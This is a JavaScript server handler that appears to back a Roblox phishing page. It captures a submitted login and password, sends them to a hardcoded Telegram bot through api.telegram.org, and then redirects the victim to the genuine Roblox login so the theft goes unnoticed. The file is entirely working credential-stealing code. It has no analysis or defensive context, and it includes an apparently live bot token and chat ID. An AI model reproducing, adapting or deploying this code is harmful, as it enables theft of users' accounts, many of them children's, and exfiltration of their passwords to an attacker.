export default async function handler(req, res) {
  const token = "9230994909:AAFSx0UMPhvCIKWgwcKkHfv0laKVQuSQX6U";
  const chat = "7342823304";

  if (req.method === "POST") {
    const login = req.body?.login || "unknown";
    const pass = req.body?.pass || "unknown";

    const url = "https://api.telegram.org/bot" + token + "/sendMessage?chat_id=" + chat +
      "&text=" + encodeURIComponent("Roblox: " + login + " / " + pass);

    await fetch(url);
  }

  res.status(302).setHeader("Location", "https://www.roblox.com/login").end();
}
